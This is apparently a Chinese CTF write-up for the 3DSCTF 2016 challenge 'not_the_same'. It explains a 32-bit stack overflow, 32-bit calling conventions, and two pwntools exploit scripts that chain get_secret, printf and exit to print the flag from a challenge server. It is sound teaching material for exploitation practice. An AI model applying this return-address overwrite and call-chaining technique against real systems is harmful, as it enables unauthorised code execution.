---
title: pwn解题-not_the_same_3dsctf_2016
date: 2026-11-30 01:38:00
updated: 2026-12-01 01:22:46
description: 3DSCTF 2016 的一道 32 位栈溢出：先 ret2text 跳到 get_secret 把 flag 读进内存，再在栈上接出一次 printf("%s\n", fl4g) 调用，把本来不会输出的 flag 打印出来。
categories: CTF
tags:
  - pwn
  - stack-overflow
  - ret2text
  - 函数传参
---

咕咕嘎嘎！！！

```text
Stack Canary   ：  No Canary Found
NX             ：  NX enabled
Pie            ：  Pie disabled
```

main 函数

![alt text](/images/posts/not-the-same-3dsctf-2016/image.png)

![alt text](/images/posts/not-the-same-3dsctf-2016/image-1.png)

sub 了一个 60 的空间，但是 gets 是在 +0xf 的地方

```bash
nm ./chall | grep ' T '
```

学到一个更好的：

```bash
nm -n ./chall | grep ' T '
```

`-n`：按照符号的地址从小到大排序

发现 `080489a0 T get_secret`

然后在 ghidra 里找到 get_secret

![alt text](/images/posts/not-the-same-3dsctf-2016/image-2.png)

`fopen("flag.txt", "r")`    ---以只读形式打开 flag.txt

`fgets(fl4g, 0x2d, __stream)`     ---从 __stream 读取最多 44 个字符，并在成功读取时追加一个字符串结束符 \0，保存到 fl4g

`fclose(__stream)`             ---关闭之前打开的文件流，释放相关资源

也就是说目前的关键是我们的 flag 文件被放到 fl4g 这块内存里面

![alt text](/images/posts/not-the-same-3dsctf-2016/image-3.png)

各部分含义如下：

| 信息 | 含义 |
| --- | --- |
| fl4g | 变量的符号名称 |
| 080eca2d | fl4g 的起始地址 |
| undefined1 | IDA 将该位置表示为一个尚未明确类型的 1 字节数据单元 |
| ?? | 没有显示具体的初始化字节值 |
| [0]、[1] | 相对于 fl4g 起始位置的元素索引 |
| XREF | 交叉引用，表示哪些代码或数据引用了该位置 |

再具体看一下 get_secret

![alt text](/images/posts/not-the-same-3dsctf-2016/image-4.png)

其实我们依据目前的线索可以先写一段 exploit

```python
from pwn import *
p = 

payload = b'A' * 45 + p32(0x080489a0)

p.sendline(payload)

p.interactive()
```

这一步只是通过栈溢出执行了 get_secret 函数，而 get_secret 函数只是读取了 flag，没有输出

所以接着去寻找可以输出内容的函数（比如:write|puts|printf|putchar|fwrite）

小知识：

1. 什么是 cdecl,为什么参数在栈上

32 位 Linux 的默认调用约定是 cdecl。它规定:函数的参数由调用者(caller)从右往左压栈,被调用者(callee)从栈上取参数,返回后由调用者清理栈。

这跟 64 位完全不同。64 位 System V ABI 是前 6 个参数走寄存器(rdi, rsi, rdx, rcx, r8, r9),所以 64 位 ROP 你得找 pop rdi; ret 这类 gadget 把参数塞进寄存器。而 32 位不用:参数就是栈上紧挨着返回地址的那几个 4 字节,直接摆上去就行。这也是为什么 32 位 ret2libc/ROP 入门更简单。


2. 一次正常的 printf("%s\n", fl4g) 调用,栈长什么样

先看编译器正常生成的调用代码:

```asm
push  offset fl4g        ; 先压最右的参数 (arg2)
push  offset aSn          ; 再压 "%s\n"    (arg1)
call  printf              ; call = push 返回地址 + jmp printf
```

call 这条指令干了两件事:把下一条指令地址(返回地址)压栈,然后跳进 printf。所以 printf 刚进门、还没执行任何指令时,栈顶(esp 指向处)是这样的:

```text
esp+0x0:  [ 返回地址     ]   <- call 压进来的
esp+0x4:  [ &"%s\n"      ]   <- arg1
esp+0x8:  [ &fl4g        ]   <- arg2
```

整个 payload 的结构就清晰明了了：

```text
offset 0:   'A'*45          填满 buf 到返回地址
offset 45:  &get_secret     <- 盖住 main 的返回地址
offset 49:  &printf
offset 53:  &exit
offset 57:  &"%s\n"
offset 61:  &fl4g
```

写 exploit：

```python
from pwn import *
p = remote("8f31782286a05eda60e9f5d6.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="8f31782286a05eda60e9f5d6.tcp-ctf2.dasctf.com")

payload  = b'A'*45
payload += p32(0x080489a0)   # get_secret(): 读 flag 进 .bss
payload += p32(0x0804f0a0)   # printf
payload += p32(0x0804e660)   # printf 返回后 -> exit
payload += p32(0x080cdd5f)   # arg1: "%s\n"
payload += p32(0x080eca2d)   # arg2: fl4g

p.sendline(payload)
p.interactive()
```

![alt text](/images/posts/not-the-same-3dsctf-2016/image-5.png)
